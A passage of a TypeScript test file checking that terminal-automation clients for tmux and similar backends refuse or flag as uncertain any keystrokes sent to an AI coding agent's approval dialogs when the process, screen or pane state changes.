          if (rest[0] === "ls") return { stdout: JSON.stringify({ sessions: [{ session_id: "session:s1", label: "work" }] }), stderr: "" };
          if (rest[0] === "window" && rest[1] === "ls") {
            return {
              stdout: JSON.stringify({
                revision: 1,
                session_id: "session:s1",
                label: "work",
                active_window_id: "window:w1",
                windows: [{ window_id: "window:w1", label: "tab1", focused_block_id: "block:b1" }],
              }),
              stderr: "",
            };
          }
          if (rest[0] === "block" && rest[1] === "ls") {
            return {
              stdout: JSON.stringify({
                blocks: [{ block_id: "block:b1", window_id: "window:w1", creator_name: "com.superlogical.terminal", label: "claude", placement: "placed" }],
              }),
              stderr: "",
            };
          }
          if (rest[0] === "capture") return { stdout: dialog, stderr: "" };
          if (rest[0] === "block" && rest[1] === "call") {
            const method = rest[rest.indexOf("-b") + 2]!;
            if (method === "process") {
              if (rexMode === "pre_probe_error") throw new Error("rex process probe failed");
              if (rexMode === "pre_fg_unknown") return { stdout: JSON.stringify({ child: { pid: 5678, name: "bash" } }), stderr: "" };
              return {
                stdout: JSON.stringify({
                  child: { pid: 5678, name: "bash" },
                  foreground: { pid: 5678, name: "claude", argv0: "claude", cwd: "/work" },
                }),
                stderr: "",
              };
            }
          }
          if (rest[0] === "send-key") {
            rexSendCalls += 1;
            if (rexMode === "keys_unavailable") throw new BackendError("unavailable", "rex send-key unavailable");
            if (rexMode === "keys_error") throw new Error("rex send-key exit 4");
          }
          return { stdout: "{}", stderr: "" };
        },
      });
      cleanups.push(() => rexClient.dispose());

      await expect(rexClient.guardedSendKeys("rex:block:b1", hash, ["enter"], { expectedPid: 5678 })).rejects.toMatchObject({
        name: "BackendError",
        code: "unavailable",
      });
      rexMode = "keys_error";
      await expect(rexClient.guardedSendKeys("rex:block:b1", hash, ["enter"], { expectedPid: 5678 })).rejects.toThrow(
        "rex send-key exit 4",
      );
      const rexSendBeforePreWrite = rexSendCalls;
      rexMode = "pre_fg_unknown";
      expect(await rexClient.guardedSendKeys("rex:block:b1", hash, ["enter"], { expectedPid: 5678 })).toMatchObject({
        type: "rejected",
        mode: "best-effort",
        code: "unavailable",
      });
      rexMode = "pre_probe_error";
      expect(await rexClient.guardedSendKeys("rex:block:b1", hash, ["enter"], { expectedPid: 5678 })).toMatchObject({
        type: "rejected",
        mode: "best-effort",
        code: "unavailable",
      });
      expect(rexSendCalls).toBe(rexSendBeforePreWrite);
    });

    it("surfaces write-phase unavailable as uncertain (never rejected/written_not_submitted) in tui-approvals and tui-prompt", async () => {
      // 1. tui-approvals over HerdrCoreClient where terminal.keys returns data.kind === "unavailable"
      const dialog = ["Bash command", "  git status", "Do you want to proceed?", "❯ 1. Yes", "  2. No"].join("\n");
      const hcServer = await createFakeHerdrCoreServer({
        getScreen: () => dialog,
        getPid: () => 4242,
        onKeys: (sock, req) => {
          sock.write(
            JSON.stringify({
              id: req.id,
              error: { code: -32000, message: "terminal.keys unavailable", data: { kind: "unavailable" } },
            }) + "\n",
          );
          return true;
        },
      });
      const hcClient = createHerdrCoreClient({ socketPath: hcServer.socketPath, snapshotCacheTtlMs: 0 });
      cleanups.push(() => hcClient.dispose());

      const ac = new AbortController();
      const approvalPane: PaneObservation = {
        terminalId: "hc:t1",
        paneId: () => "hc:t1",
        request: mockBackendRequest(async (method, params, options) => {
          if (method === "agent.get") {
            return { type: "agent_info", agent: makeAgent({ terminal_id: "hc:t1", pane_id: "hc:t1", agent_status: "blocked" }) };
          }
          return hcClient.request(method, params, options);
        }),
        signal: ac.signal,
      };
      const support = createTuiApprovalSupport({
        label: "Claude Code",
        readProcessInstanceId: async (livePid) => `${livePid}@1`,
      });
      const target: ConfigTarget = { pid: 4242, ref: { kind: "id", value: "s-1" }, instanceId: "4242@1" };
      const ctx: ApprovalContext = { pane: approvalPane, status: "blocked" };
      const snap = await support.snapshotApprovals!(target, null, ac.signal, ctx);
      const card = snap !== "unsupported" ? snap.pending[0]! : null;
      const approvalRes = await support.resolveApproval!(target, card!.id, { type: "allow" }, ac.signal, ctx);
      expect(approvalRes.type).toBe("uncertain");

      // 2. tui-prompt over TmuxClient where guarded Enter's tmux send-keys throws BackendError("unavailable")
      const emptyBox = ["────────────────────────────────────────", "❯ ", "────────────────────────────────────────"].join("\n");
      const pastedBox = ["────────────────────────────────────────", "❯ hello world", "────────────────────────────────────────"].join("\n");
      let screen = emptyBox;
      const tmuxClient = createTmuxClient({
        snapshotCacheTtlMs: 0,
        execTmux: async (args) => {
          if (args[0] === "capture-pane") return { stdout: screen, stderr: "" };
          if (args[0] === "list-panes") {
            return {
              stdout:
                ["%1", "$0", "main", "@0", "work", "0", "1", "/work", "1234", "/dev/pts/1", "claude", "claude"].join(
                  TMUX_FIELD_SEP,
                ) + "\n",
              stderr: "",
            };
          }
          if (args[0] === "send-keys") {
            if (args.includes("-l")) {
              screen = pastedBox;
              return { stdout: "", stderr: "" };
            }
            throw new BackendError("unavailable", "tmux send-keys failed mid-write");
          }
          return { stdout: "", stderr: "" };
        },
        inspectProcess: async () => ({
          pane_id: "tmux:%1",
          shell_pid: 1234,
          foreground_process_group_id: 1234,
          tty: "/dev/pts/1",
          foreground_processes: [{ pid: 1234, name: "claude", argv: ["claude"], cwd: "/work" }],
        }),
      });
      cleanups.push(() => tmuxClient.dispose());

      const promptSupport = createTuiPromptSupport({ harness: "claude", label: "Claude Code", nativeKind: "claude" });
      const promptRes = await promptSupport.submitPrompt(
        { pid: 1234, ref: { kind: "id", value: "s-1" }, instanceId: "1234@1", paneId: "tmux:%1", terminalId: "tmux:%1" },
        "hello world",
        {
          delivery: "auto",
          signal: ac.signal,
          promptSettleMs: 0,
          capabilities: () => tmuxClient.capabilities("tmux:%1"),
          request: mockBackendRequest(async (method, params, options) => {
            if (method === "agent.get") {
              return { type: "agent_info", agent: makeAgent({ agent: "claude", agent_status: "idle" }) };
            }
            return tmuxClient.request(method, params, options);
          }),
        },
      );
      expect(promptRes.type).toBe("uncertain");
    });

    it("multi-step approval navigation (navigateAndConfirmMenu) returns uncertain with zero further keys when PID changes after step 2's screen read before Enter", async () => {
      const opt2Label = "Yes, and always allow access to /tmp/pmx-workspace from this project";
      const screenOnOpt1 = [
        "────────────────────────────────────────",
        " Bash command",
        "  git status",
        " Do you want to proceed?",
        " ❯ 1. Yes",
        `   2. ${opt2Label}`,
        "   3. No",
        " Esc to cancel",
      ].join("\n");
      const screenOnOpt2 = screenOnOpt1.replace(" ❯ 1. Yes", "   1. Yes").replace(`   2. ${opt2Label}`, ` ❯ 2. ${opt2Label}`);

      let screen = screenOnOpt1;
      let pid = 4200;
      let enterGuardReadPending = false;
      const sendKeysCmds: string[][] = [];
      const tmuxClient = createTmuxClient({
        snapshotCacheTtlMs: 0,
        execTmux: async (args) => {
          if (args[0] === "capture-pane") {
            const current = screen;
            if (enterGuardReadPending) {
              // Mutate PID AFTER Enter's guardedSendKeys screen read and BEFORE paneSendKeys!
              enterGuardReadPending = false;
              pid = 9999;
            }
            return { stdout: current, stderr: "" };
          }
          if (args[0] === "list-panes") {
            return {
              stdout:
                ["%1", "$0", "main", "@0", "work", "0", "1", "/work", String(pid), "/dev/pts/1", "claude", "claude"].join(
                  TMUX_FIELD_SEP,
                ) + "\n",
              stderr: "",
            };
          }
          if (args[0] === "send-keys") {
            sendKeysCmds.push([...args]);
            if (args.includes("Down")) {
              screen = screenOnOpt2;
            }
            return { stdout: "", stderr: "" };
          }
          return { stdout: "", stderr: "" };
        },
        inspectProcess: async () => ({
          pane_id: "tmux:%1",
          shell_pid: pid,
          foreground_process_group_id: pid,
          tty: "/dev/pts/1",
          foreground_processes: [{ pid, name: "claude", argv: ["claude"], cwd: "/work" }],
        }),
      });
      cleanups.push(() => tmuxClient.dispose());

      const ac = new AbortController();
      const pane: PaneObservation = {
        terminalId: "tmux:%1",
        paneId: () => "tmux:%1",
        request: mockBackendRequest(async (method, params, options) => {
          if (method === "agent.get") {
            return { type: "agent_info", agent: makeAgent({ agent: "claude", agent_status: "blocked" }) };
          }
          if (method === "pane.guarded_send_keys" && Array.isArray(params?.keys) && params.keys.includes("enter")) {
            enterGuardReadPending = true;
          }
          return tmuxClient.request(method, params, options);
        }),
        signal: ac.signal,
      };
      const support = createTuiApprovalSupport({
        label: "Claude Code",
        harness: "claude",
        sleep: async () => {},
        navSettleDelaysMs: [10, 10],
        readProcessInstanceId: async (livePid) => `${livePid}@1`,
        allowNonOnceOptionTargets: true,
      });
      const target: ConfigTarget = { pid: 4200, ref: { kind: "id", value: "s-1" }, instanceId: "4200@1" };
      const ctx: ApprovalContext = { pane, status: "blocked" };

      const snap = await support.snapshotApprovals!(target, null, ac.signal, ctx);
      const card = snap !== "unsupported" ? snap.pending[0]! : null;
      const res = await support.resolveApproval!(
        target,
        card!.id,
        { type: "allow", option: { index: 2, label: opt2Label, scope: "persistent" } },
        ac.signal,
        ctx,
      );

      // Step 1 (`down`) landed; step 2 (`enter`) was rejected with `process_changed` BEFORE send-keys ->
      // navigateAndConfirmMenu MUST latch `uncertain` and send ZERO `Enter` keys.
      expect(res.type).toBe("uncertain");
      expect(sendKeysCmds).toEqual([["send-keys", "-t", "%1", "--", "Down"]]);
    });

    it("rejects with zero keys when a tmux pane enters copy-mode or changes screen while keys are about to be sent (with and without expectedPid)", async () => {
      const dialog = ["Bash command", "  git status", "Do you want to proceed?", "❯ 1. Yes", "  2. No"].join("\n");
      const hash = hashGuardedScreen(dialog, "approval_dialog");

      for (const change of ["copy-mode", "screen"] as const) {
        for (const expectedPid of [1234, undefined] as const) {
          let listCount = 0;
          let screen = dialog;
          let inCopyMode = false;
          const sentCmds: string[][] = [];
          const client = createTmuxClient({
            snapshotCacheTtlMs: 0,
            execTmux: async (args) => {
              if (args[0] === "list-panes") {
                listCount += 1;
                // The second listing is the one made by `paneSendKeys`, after the first screen comparison.
                if (change === "screen" && listCount === 2) screen = dialog.replace("git status", "git push");
                const row = [
                  "%1", "$0", "main", "@0", "work", "0", "1", "/work", "100", "/dev/pts/1", "claude",
                  inCopyMode ? "1" : "0", "0", "0", "120", "40", "claude",
                ];
                return { stdout: `${row.join(TMUX_FIELD_SEP)}\n`, stderr: "" };
              }
              if (args[0] === "capture-pane") {
                // The copy-mode header sits outside the dialog, so the `approval_dialog` hash still matches.
                if (change === "copy-mode") inCopyMode = true;
                return { stdout: `[0/0]\n${screen}`, stderr: "" };
              }
              if (args[0] === "send-keys") sentCmds.push([...args]);
              return { stdout: "", stderr: "" };
            },
            inspectProcess: async () => ({
              pane_id: "tmux:%1",
              shell_pid: 100,
              foreground_process_group_id: 1234,
              tty: "/dev/pts/1",
              foreground_processes: [{ pid: 1234, name: "claude", argv: ["claude"], cwd: "/work" }],
            }),
          });
          cleanups.push(() => client.dispose());

          const res = await client.guardedSendKeys("tmux:%1", hash, ["enter"], {
            ...(expectedPid !== undefined ? { expectedPid } : {}),
            screenHashMode: "approval_dialog",
          });

          expect(res).toMatchObject({ type: "rejected", code: change === "screen" ? "screen_changed" : "unavailable" });
          if (change === "copy-mode") expect(res).toMatchObject({ message: expect.stringMatching(/copy-mode/i) });
          expect(sentCmds).toEqual([]);
        }
      }
    });
  });
});
